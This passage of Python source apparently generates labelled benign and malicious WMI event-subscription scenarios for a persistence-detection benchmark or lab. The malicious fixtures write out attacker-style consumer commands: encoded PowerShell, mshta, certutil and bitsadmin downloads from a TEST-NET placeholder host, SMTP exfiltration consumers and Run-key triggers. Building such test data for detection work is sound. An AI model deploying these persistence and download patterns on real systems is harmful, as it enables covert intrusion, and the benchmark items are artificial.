            filter_name="Archive Sync Timer",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'ArchiveSyncTimer'",
            consumer_name="Archive Sync Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": r'robocopy.exe "D:\Archive" "E:\Mirror" /E /R:1 /W:2'
            },
            event_namespace="root\\default",
            processes=[
                {
                    "UtcTime": "2026-11-20T09:01:00Z",
                    "Image": r"C:\Windows\System32\robocopy.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": r'robocopy.exe "D:\Archive" "E:\Mirror" /E /R:1 /W:2',
                    "User": USER_SYSTEM,
                }
            ],
        )
    )

    scenarios.append(
        _single_benign(
            "DB25_process_telemetry_unrelated_noise",
            "DB25",
            "process-telemetry-benign",
            "Benign subscription paired with unrelated explorer.exe -> cmd.exe background process noise in process_events.jsonl.",
            ["process-telemetry", "noise-filtering"],
            filter_name="Timezone Drift Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 900 WHERE TargetInstance ISA 'Win32_TimeZone'",
            consumer_name="Timezone Drift Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\TimeAudit\tz.log",
                "Text": "Timezone configuration changed",
            },
            processes=[
                {
                    "UtcTime": "2026-11-20T09:02:15Z",
                    "Image": r"C:\Windows\System32\cmd.exe",
                    "ParentImage": r"C:\Windows\Explorer.EXE",
                    "CommandLine": r"cmd.exe /c echo interactive-user-shell > %TEMP%\benign_note.txt",
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    scenarios.append(
        _single_benign(
            "DB26_principal_local_service",
            "DB26",
            "principal-diversity",
            "Benign audit created under NT AUTHORITY\\LOCAL SERVICE (S-1-5-19) watching Win32_TimeZone.",
            ["principal-diversity", "local-service"],
            filter_name="Time Configuration Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_TimeZone'",
            consumer_name="Time Configuration EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={"SourceName": "NT230 Time Audit", "EventType": "4", "Category": "0"},
            creator_sid=SID_LOCAL_SERVICE,
            creator_user=USER_LOCAL_SERVICE,
        )
    )

    scenarios.append(
        _single_benign(
            "DB27_principal_network_service",
            "DB27",
            "principal-diversity",
            "Benign network configuration logger created under NT AUTHORITY\\NETWORK SERVICE (S-1-5-20).",
            ["principal-diversity", "network-service"],
            filter_name="NIC Configuration Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_NetworkAdapterConfiguration'",
            consumer_name="NIC Configuration Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\NetAudit\nic.log",
                "Text": "Adapter configuration updated",
            },
            creator_sid=SID_NETWORK_SERVICE,
            creator_user=USER_NETWORK_SERVICE,
        )
    )

    scenarios.append(
        _single_benign(
            "DB28_principal_admins_wql_service",
            "DB28",
            "principal-diversity",
            "Benign service audit registered by BUILTIN\\Administrators (S-1-5-32-544) and activated under SYSTEM.",
            ["principal-diversity", "admins", "hard-negative"],
            filter_name="Admin Service Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 120 WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="Admin Service EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={"SourceName": "NT230 Admin Service Audit", "EventType": "4", "Category": "0"},
            creator_sid=SID_ADMINS,
            creator_user=USER_ADMINS,
            activation_user=USER_SYSTEM,
        )
    )

    scenarios.append(
        _single_benign(
            "DB29_principal_helpdesk_logfile",
            "DB29",
            "principal-diversity",
            "Benign disk audit created by NT230LAB\\helpdesk logging to ProgramData; exercises R05+R09+R13 false-positive boundary.",
            ["principal-diversity", "helpdesk", "hard-negative"],
            filter_name="Helpdesk Disk Probe",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 900 WHERE TargetInstance ISA 'Win32_LogicalDisk'",
            consumer_name="Helpdesk Disk Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\ProgramData\Helpdesk\disk-probe.log",
                "Text": "Disk probe entry",
            },
            creator_sid=SID_HELPDESK,
            creator_user=USER_HELPDESK,
            activation_user=USER_HELPDESK,
        )
    )

    scenarios.append(
        _single_benign(
            "DB30_custom_ns_standardcimv2",
            "DB30",
            "custom-event-namespace",
            "Benign network adapter audit querying root\\StandardCimv2 with duplicate 5861 records.",
            ["custom-event-namespace", "duplicate-5861", "hard-negative"],
            filter_name="StandardCimv2 NetAdapter Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 300 WHERE TargetInstance ISA 'MSFT_NetAdapter'",
            consumer_name="NetAdapter EventLog",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={"SourceName": "NT230 NetAdapter Audit", "EventType": "4", "Category": "0"},
            event_namespace="root\\StandardCimv2",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            duplicate_5861=2,
            host=HOST_WIN11,
        )
    )

    # ======================================================================
    # MALICIOUS SCENARIOS (DM01 - DM30)
    # ======================================================================

    # --- Structural Diversity - Malicious (DM01 - DM07) ---
    # DM01: multi-consumer filter (1 filter -> CommandLine + ActiveScript)
    f_dm01 = _filter_obj(
        "Dual Stage Loader Filter",
        "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'notepad.exe'",
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm01_a = _consumer_obj(
        "Dual Stage Rundll32",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": r"rundll32.exe C:\Users\Public\stage1.dll,Entry"},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm01_b = _consumer_obj(
        "Dual Stage VBScript",
        "ActiveScriptEventConsumer",
        {
            "ScriptingEngine": "VBScript",
            "ScriptText": (
                'Set fso = CreateObject("Scripting.FileSystemObject")\n'
                'Set f = fso.CreateTextFile("C:\\Users\\Public\\nt230_d12_marker.txt", True)\n'
                f'f.WriteLine "{MARKER_TEXT}"\n'
                "f.Close\n"
            ),
        },
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM01_multi_consumer_dual_exec",
            label=1,
            variant="DM01",
            family="multi-consumer-malicious",
            description="Multi-consumer filter: one process-creation filter bound to both CommandLineEventConsumer and ActiveScriptEventConsumer.",
            tags=["multi-consumer", "structural", "rundll32", "activescript", "process-telemetry"],
            filters=[f_dm01],
            consumers=[c_dm01_a, c_dm01_b],
            bindings=[
                _binding_obj(f_dm01["name"], c_dm01_a["name"], creator_sid=SID_STUDENT),
                _binding_obj(f_dm01["name"], c_dm01_b["name"], creator_sid=SID_STUDENT),
            ],
            events=[
                _event_5861(f_dm01, c_dm01_a, record_id=3201),
                _event_5861(
                    f_dm01,
                    c_dm01_b,
                    time_created="2026-11-20T09:10:02.0000000Z",
                    record_id=3202,
                ),
            ],
            processes=[
                {
                    "UtcTime": "2026-11-20T09:10:15Z",
                    "Image": r"C:\Windows\System32\rundll32.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": r"rundll32.exe C:\Users\Public\stage1.dll,Entry",
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    # DM02: multi-consumer filter (CommandLine + LogFile marker logger)
    f_dm02 = _filter_obj(
        "Timer Dual Beacon Filter",
        "SELECT * FROM __TimerEvent WHERE TimerID = 'DualBeaconTimer'",
        event_namespace="root\\default",
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm02_a = _consumer_obj(
        "Timer Dual Encoded Cmd",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": f"powershell.exe -NoProfile -EncodedCommand {ENCODED_PAYLOAD}"},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm02_b = _consumer_obj(
        "Timer Dual Beacon Log",
        "LogFileEventConsumer",
        {"LogFilePath": r"%TEMP%\beacon_exec.log", "Text": MARKER_TEXT},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM02_multi_consumer_cmd_plus_log",
            label=1,
            variant="DM02",
            family="multi-consumer-malicious",
            description="Multi-consumer filter combining encoded PowerShell CommandLineEventConsumer with %TEMP% LogFileEventConsumer.",
            tags=["multi-consumer", "structural", "encoded", "logfile"],
            filters=[f_dm02],
            consumers=[c_dm02_a, c_dm02_b],
            bindings=[
                _binding_obj(f_dm02["name"], c_dm02_a["name"], creator_sid=SID_STUDENT),
                _binding_obj(f_dm02["name"], c_dm02_b["name"], creator_sid=SID_STUDENT),
            ],
            events=[
                _event_5861(f_dm02, c_dm02_a, record_id=3210),
                _event_5861(
                    f_dm02,
                    c_dm02_b,
                    time_created="2026-11-20T09:10:04.0000000Z",
                    record_id=3211,
                ),
            ],
        )
    )

    # DM03: multi-chain mixed bundle (benign SCM chain + malicious mshta chain)
    f_dm03_benign = _filter_obj(
        "SCM Event Log Filter",
        "select * from MSFT_SCMEventLogEvent",
        creator_sid=SID_ADMINS,
        creator_user=USER_ADMINS,
    )
    c_dm03_benign = _consumer_obj(
        "SCM Event Log Consumer",
        "NTEventLogEventConsumer",
        {
            "Category": "0",
            "EventType": "1",
            "NameOfUserSIDProperty": "sid",
            "SourceName": "Service Control Manager",
        },
        creator_sid=SID_ADMINS,
        creator_user=USER_ADMINS,
    )
    f_dm03_mal = _filter_obj(
        "Shell Launch Hook",
        "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'explorer.exe'",
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm03_mal = _consumer_obj(
        "Shell Launch Helper",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": f"mshta.exe {TEST_NET_URL}/stage.hta"},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM03_multi_chain_mixed_bundle",
            label=1,
            variant="DM03",
            family="multi-chain-mixed",
            description="Multi-chain bundle mixing an allowlisted benign SCM subscription with a malicious mshta TEST-NET-2 subscription.",
            tags=["multi-chain", "structural", "mshta", "network", "process-telemetry"],
            filters=[f_dm03_benign, f_dm03_mal],
            consumers=[c_dm03_benign, c_dm03_mal],
            bindings=[
                _binding_obj(f_dm03_benign["name"], c_dm03_benign["name"], creator_sid=SID_ADMINS),
                _binding_obj(f_dm03_mal["name"], c_dm03_mal["name"], creator_sid=SID_STUDENT),
            ],
            events=[
                _event_5861(f_dm03_benign, c_dm03_benign, record_id=3220),
                _event_5861(
                    f_dm03_mal,
                    c_dm03_mal,
                    time_created="2026-11-20T09:11:00.0000000Z",
                    record_id=3221,
                ),
            ],
            processes=[
                {
                    "UtcTime": "2026-11-20T09:11:12Z",
                    "Image": r"C:\Windows\System32\mshta.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": f"mshta.exe {TEST_NET_URL}/stage.hta",
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    # DM04: orphan filter (malicious trace filter in custom namespace)
    f_dm04 = _filter_obj(
        "Windows Update Trace Staging",
        "SELECT * FROM Win32_ProcessStartTrace WHERE ProcessName = 'powershell.exe'",
        namespace="root\\Staging",
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM04_orphan_filter_staged_trace",
            label=1,
            variant="DM04",
            family="orphan-filter-malicious",
            description="Orphan malicious Win32_ProcessStartTrace filter staged in custom namespace root\\Staging without consumer/binding.",
            tags=["orphan-filter", "structural", "custom-namespace", "process-trace", "repo-only"],
            filters=[f_dm04],
            consumers=[],
            bindings=[],
            events=[],
        )
    )

    # DM05: orphan consumer (staged encoded PowerShell consumer without filter/binding)
    c_dm05 = _consumer_obj(
        "Staged Encoded Runner",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": f"powershell.exe -NoP -EncodedCommand {ENCODED_PAYLOAD}"},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM05_orphan_consumer_staged_cmd",
            label=1,
            variant="DM05",
            family="orphan-consumer-malicious",
            description="Orphan malicious CommandLineEventConsumer carrying encoded PowerShell without filter or binding.",
            tags=["orphan-consumer", "structural", "encoded", "repo-only"],
            filters=[],
            consumers=[c_dm05],
            bindings=[],
            events=[],
        )
    )

    # DM06: missing binding (malicious filter + ActiveScript consumer, binding deleted after activation)
    f_dm06 = _filter_obj(
        "Unlinked Process Watcher",
        "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'cmd.exe'",
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm06 = _consumer_obj(
        "Unlinked Script Payload",
        "ActiveScriptEventConsumer",
        {
            "ScriptingEngine": "VBScript",
            "ScriptText": (
                'Set sh = CreateObject("WScript.Shell")\n'
                f'sh.Run "cmd.exe /c echo {MARKER_TEXT} > C:\\Users\\Public\\unlinked.txt", 0, False\n'
            ),
        },
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM06_missing_binding_unlinked_pair",
            label=1,
            variant="DM06",
            family="missing-binding-malicious",
            description="Malicious filter and ActiveScriptEventConsumer with missing binding in repository (deleted after 5861 activation).",
            tags=["missing-binding", "structural", "activescript"],
            filters=[f_dm06],
            consumers=[c_dm06],
            bindings=[],
            events=[_event_5861(f_dm06, c_dm06, record_id=3230)],
        )
    )

    # DM07: dangling binding (binding points to missing filter + certutil consumer)
    c_dm07 = _consumer_obj(
        "Dangling Certutil Consumer",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": f"certutil.exe -urlcache -f {TEST_NET_URL}/p.txt %TEMP%\\p.txt"},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM07_dangling_binding_missing_filter",
            label=1,
            variant="DM07",
            family="dangling-binding-malicious",
            description="Dangling __FilterToConsumerBinding pointing to a missing filter and an existing certutil CommandLineEventConsumer.",
            tags=["dangling-binding", "structural", "certutil", "network", "repo-only"],
            filters=[],
            consumers=[c_dm07],
            bindings=[_binding_obj("MissingFilter_4a9c", c_dm07["name"], creator_sid=SID_STUDENT)],
            events=[],
        )
    )

    # --- Medium-Risk Consumer Classes in Malicious Contexts (DM08 - DM12) ---
    scenarios.append(
        _single_malicious(
            "DM08_malicious_logfile_proc_recon",
            "DM08",
            "medium-risk-malicious",
            "Malicious LogFileEventConsumer (+8) masquerading as telemetry and dumping Win32_Process command lines to C:\\Users\\Public.",
            ["medium-risk-consumer", "logfile-consumer", "masquerade", "recon"],
            filter_name="Windows Telemetry Proc Collector",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process'",
            consumer_name="Windows Telemetry Log Sink",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"C:\Users\Public\proc_recon.log",
                "Text": "%TargetInstance.Name% :: %TargetInstance.CommandLine%",
            },
            creator_sid=SID_STUDENT,
            creator_user=USER_STUDENT,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM09_malicious_logfile_logon_staging",
            "DM09",
            "medium-risk-malicious",
            "Malicious LogFileEventConsumer (+8) in custom namespace root\\HiddenAudit logging Win32_LogonSession to %APPDATA% (repo-only).",
            ["medium-risk-consumer", "logfile-consumer", "custom-namespace", "repo-only", "logon-wql"],
            filter_name="Session Staging Filter",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_LogonSession'",
            consumer_name="Session Staging File",
            consumer_class="LogFileEventConsumer",
            consumer_properties={
                "LogFilePath": r"%APPDATA%\sess_trace.log",
                "Text": "Logon=%TargetInstance.LogonId%",
            },
            filter_namespace="root\\HiddenAudit",
            include_5861=False,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM10_malicious_smtp_exfil_logon",
            "DM10",
            "medium-risk-malicious",
            "Malicious SMTPEventConsumer (+10) triggered on Win32_LogonSession (WITHIN 2) with TEST-NET-2 exfiltration URI in body.",
            ["medium-risk-consumer", "smtp-consumer", "network", "logon-wql"],
            filter_name="Logon Relay Hook",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 2 WHERE TargetInstance ISA 'Win32_LogonSession'",
            consumer_name="Logon Relay Mailer",
            consumer_class="SMTPEventConsumer",
            consumer_properties={
                "Subject": "Host session notification",
                "Message": f"Beacon payload: {TEST_NET_URL}/beacon?id=%TargetInstance.LogonId%",
                "ToLine": "drop@example.invalid",
            },
            creator_sid=SID_STUDENT,
            creator_user=USER_STUDENT,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM11_malicious_smtp_proc_beacon",
            "DM11",
            "medium-risk-malicious",
            "Malicious SMTPEventConsumer (+10) in root\\Exfil triggered by Win32_ProcessStartTrace with Invoke-WebRequest indicator.",
            ["medium-risk-consumer", "smtp-consumer", "custom-namespace", "network", "process-trace"],
            filter_name="Defender Alert Forwarder",
            query="SELECT * FROM Win32_ProcessStartTrace WHERE ProcessName = 'powershell.exe'",
            consumer_name="Defender Alert Relay",
            consumer_class="SMTPEventConsumer",
            consumer_properties={
                "Subject": "Windows Defender Alert",
                "Message": f"Invoke-WebRequest {TEST_NET_URL}/cb",
                "ToLine": "exfil@example.invalid",
            },
            filter_namespace="root\\Exfil",
            creator_sid=SID_STUDENT,
            creator_user=USER_STUDENT,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM12_malicious_nteventlog_spoof",
            "DM12",
            "medium-risk-malicious",
            "Malicious NTEventLogEventConsumer (+5) masquerading as Service Control Manager on RegistryKeyChangeEvent.",
            ["medium-risk-consumer", "eventlog-consumer", "masquerade", "registry-wql"],
            filter_name="Service Control Manager Sync",
            query=(
                "SELECT * FROM RegistryKeyChangeEvent WHERE Hive = 'HKEY_LOCAL_MACHINE' "
                "AND KeyPath = 'SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run'"
            ),
            consumer_name="Service Control Manager Log",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={
                "SourceName": "Microsoft-Windows-Security-Auditing",
                "EventType": "1",
                "Category": "0",
                "InsertionStringTemplates": f"%TEMP%\\{MARKER_TEXT}",
            },
            event_namespace="root\\default",
            filter_namespace="root\\SpoofAudit",
            creator_sid=SID_STUDENT,
            creator_user=USER_STUDENT,
        )
    )

    # --- Telemetry Availability & Duplicate 5861 - Malicious (DM13 - DM16) ---
    scenarios.append(
        _single_malicious(
            "DM13_repo_only_no_5861_cmd",
            "DM13",
            "repo-only",
            "Repo-only malicious subscription (missing 5861): Service WQL triggers wscript.exe in %LOCALAPPDATA%.",
            ["repo-only", "missing-5861", "wscript", "service-wql"],
            filter_name="Service Sync Script",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="Service Sync Runner",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": r"wscript.exe %LOCALAPPDATA%\sync.vbs"},
            include_5861=False,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM14_event_only_fallback_jscript",
            "DM14",
            "event-only",
            "Event-only fallback: repository empty, 5861 preserves JScript ActiveScriptEventConsumer with MSXML2.XMLHTTP.",
            ["event-only", "fallback", "activescript", "network"],
            filter_name="Browser Sync Watcher",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'msedge.exe'",
            consumer_name="Browser Sync Script",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "JScript",
                "ScriptText": (
                    'var x = new ActiveXObject("MSXML2.XMLHTTP");\n'
                    f'x.open("GET", "{TEST_NET_URL}/cfg", false);\n'
                    "x.send();\n"
                ),
            },
            include_repo=False,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM15_event_only_fallback_cmd_system",
            "DM15",
            "event-only",
            "Event-only fallback: CreatorSID=SYSTEM in 5861 body while activation User=student; bitsadmin transfer to %TEMP%.",
            ["event-only", "fallback", "bitsadmin", "network", "principal-mismatch"],
            filter_name="Background Fetch Job",
            query="SELECT * FROM __TimerEvent WHERE TimerID = 'BgFetchTimer'",
            consumer_name="Background Fetch Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": f"bitsadmin.exe /transfer job {TEST_NET_URL}/b %TEMP%\\b.txt"
            },
            event_namespace="root\\default",
            creator_sid=SID_SYSTEM,
            creator_user=USER_SYSTEM,
            activation_user=USER_STUDENT,
            include_repo=False,
        )
    )

    # DM16: duplicate 5861 with mixed activation users
    f_dm16 = _filter_obj(
        "Ext Loader Filter",
        "SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'calc.exe'",
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    c_dm16 = _consumer_obj(
        "Ext Loader Consumer",
        "CommandLineEventConsumer",
        {"CommandLineTemplate": r"rundll32.exe %APPDATA%\ext.dll,Entry"},
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
    )
    scenarios.append(
        _bundle(
            scenario_id="DM16_duplicate_5861_mixed_users",
            label=1,
            variant="DM16",
            family="duplicate-5861",
            description="Duplicate 5861 activation records (4 activations alternating SYSTEM and student) for rundll32 %APPDATA% consumer.",
            tags=["duplicate-5861", "rundll32", "principal-mismatch"],
            filters=[f_dm16],
            consumers=[c_dm16],
            bindings=[_binding_obj(f_dm16["name"], c_dm16["name"], creator_sid=SID_STUDENT)],
            events=[
                _event_5861(f_dm16, c_dm16, activation_user=USER_SYSTEM, time_created="2026-11-20T09:10:00.0000000Z", record_id=3301),
                _event_5861(f_dm16, c_dm16, activation_user=USER_SYSTEM, time_created="2026-11-20T09:11:00.0000000Z", record_id=3302),
                _event_5861(f_dm16, c_dm16, activation_user=USER_STUDENT, time_created="2026-11-20T09:12:00.0000000Z", record_id=3303),
                _event_5861(f_dm16, c_dm16, activation_user=USER_STUDENT, time_created="2026-11-20T09:13:00.0000000Z", record_id=3304),
            ],
        )
    )

    # --- WQL Triggers, Namespaces & Query Formatting - Malicious (DM17 - DM22) ---
    scenarios.append(
        _single_malicious(
            "DM17_reg_value_change_cmd",
            "DM17",
            "wql-registry-value",
            "RegistryValueChangeEvent trigger on Run key writing marker to %LOCALAPPDATA%.",
            ["registry-wql", "commandline-consumer"],
            filter_name="RunValue Persistence Watcher",
            query=(
                "SELECT * FROM RegistryValueChangeEvent WHERE Hive = 'HKEY_LOCAL_MACHINE' "
                "AND KeyPath = 'SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run' "
                "AND ValueName = 'Updater'"
            ),
            consumer_name="RunValue Persistence Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": f'cmd.exe /c echo {MARKER_TEXT} > "%LOCALAPPDATA%\\regval.txt"'
            },
            event_namespace="root\\default",
        )
    )

    scenarios.append(
        _single_malicious(
            "DM18_instance_operation_logon",
            "DM18",
            "wql-logon-session",
            "__InstanceOperationEvent (WITHIN 3) on Win32_LogonSession triggering inline VBScript WScript.Shell.",
            ["logon-wql", "activescript", "within-3"],
            filter_name="Logon Session Hook",
            query="SELECT * FROM __InstanceOperationEvent WITHIN 3 WHERE TargetInstance ISA 'Win32_LogonSession'",
            consumer_name="Logon Session Action",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "VBScript",
                "ScriptText": (
                    'Set sh = CreateObject("WScript.Shell")\n'
                    f'sh.Run "cmd.exe /c echo {MARKER_TEXT} > %TEMP%\\logon.txt", 0, False\n'
                ),
            },
        )
    )

    scenarios.append(
        _single_malicious(
            "DM19_process_stop_trace_ps",
            "DM19",
            "wql-process-stop-trace",
            "Win32_ProcessStopTrace (no WITHIN) launching pwsh.exe -enc with matching WmiPrvSE process telemetry.",
            ["process-trace", "pwsh", "encoded", "process-telemetry"],
            filter_name="Process Exit Callback",
            query="SELECT * FROM Win32_ProcessStopTrace WHERE ProcessName = 'svchost.exe'",
            consumer_name="Process Exit Runner",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": f"pwsh.exe -NoP -enc {BASE64_MARKER_ONLY}"},
            processes=[
                {
                    "UtcTime": "2026-11-20T09:15:10Z",
                    "Image": r"C:\Program Files\PowerShell\7\pwsh.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": f"pwsh.exe -NoP -enc {BASE64_MARKER_ONLY}",
                    "User": USER_STUDENT,
                }
            ],
            host=HOST_WIN11,
        )
    )

    scenarios.append(
        _single_malicious(
            "DM20_custom_event_ns_defender",
            "DM20",
            "custom-event-namespace",
            "Dual custom namespaces: filter stored in root\\HiddenPersist watching event_namespace root\\Microsoft\\Windows\\Defender.",
            ["custom-event-namespace", "custom-namespace", "regsvr32"],
            filter_name="Defender Threat Callback",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process'",
            consumer_name="Defender Threat Handler",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": r"regsvr32.exe /s /n /u %PUBLIC%\mod.dll"},
            event_namespace="root\\Microsoft\\Windows\\Defender",
            filter_namespace="root\\HiddenPersist",
        )
    )

    scenarios.append(
        _single_malicious(
            "DM21_query_case_whitespace_obf",
            "DM21",
            "query-formatting",
            "Obfuscated lowercase/multiline/tabbed/double-quoted WQL query triggering cscript.exe in %APPDATA%.",
            ["query-formatting", "whitespace", "case-variation", "cscript"],
            filter_name="Doc Task Watcher",
            query=(
                'select  *\n\tfrom  __instancecreationevent\n\twithin  2\n'
                '\twhere  (targetinstance  isa  "win32_process")'
            ),
            consumer_name="Doc Task Runner",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": r"cscript.exe //nologo %APPDATA%\task.js"},
        )
    )

    scenarios.append(
        _single_malicious(
            "DM22_startup_command_within60",
            "DM22",
            "wql-startup-command",
            "Win32_StartupCommand (WITHIN 60) paired with VBScript ADODB.Stream writing marker to %USERPROFILE%.",
            ["startup-wql", "activescript", "within-60"],
            filter_name="Startup Entry Monitor",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_StartupCommand'",
            consumer_name="Startup Entry Handler",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "VBScript",
                "ScriptText": (
                    'Set st = CreateObject("ADODB.Stream")\n'
                    "st.Type = 2\n"
                    "st.Open\n"
                    f'st.WriteText "{MARKER_TEXT}"\n'
                    'st.SaveToFile "%USERPROFILE%\\startup_m.txt", 2\n'
                ),
            },
        )
    )

    # --- Payload, Path, Casing, Env-Var, LOLBin, Script & Principal Variants (DM23 - DM30) ---
    scenarios.append(
        _single_malicious(
            "DM23_casing_env_comspec_lolbin",
            "DM23",
            "casing-env-lolbin",
            "Mixed-case LOLBin and %ComSpec% expansion invoking PoWeRsHeLl.ExE with FromBase64String and process telemetry.",
            ["casing-variant", "env-var", "lolbin", "encoded", "process-telemetry"],
            filter_name="Host Compat Check",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'taskmgr.exe'",
            consumer_name="Host Compat Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    f'%ComSpec% /c PoWeRsHeLl.ExE -NoP -c "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(\'{BASE64_MARKER_ONLY}\'))"'
                )
            },
            processes=[
                {
                    "UtcTime": "2026-11-20T09:17:00Z",
                    "Image": r"C:\Windows\System32\cmd.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": (
                        f'C:\\Windows\\System32\\cmd.exe /c PoWeRsHeLl.ExE -NoP -c "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(\'{BASE64_MARKER_ONLY}\'))"'
                    ),
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    scenarios.append(
        _single_malicious(
            "DM24_sysroot_pwsh_frombase64",
            "DM24",
            "env-var-principal",
            "Full %SystemRoot% path to powershell.exe with FromBase64String under Domain Admin SID and process telemetry.",
            ["env-var", "encoded", "principal-diversity", "process-telemetry"],
            filter_name="Domain Sync Helper",
            query="SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'conhost.exe'",
            consumer_name="Domain Sync Runner",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    rf'%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -NoP -c "[Convert]::FromBase64String(\'{BASE64_MARKER_ONLY}\')"'
                )
            },
            creator_sid=SID_DOMAIN_ADMIN,
            creator_user=USER_DOMAIN_ADMIN,
            processes=[
                {
                    "UtcTime": "2026-11-20T09:18:00Z",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
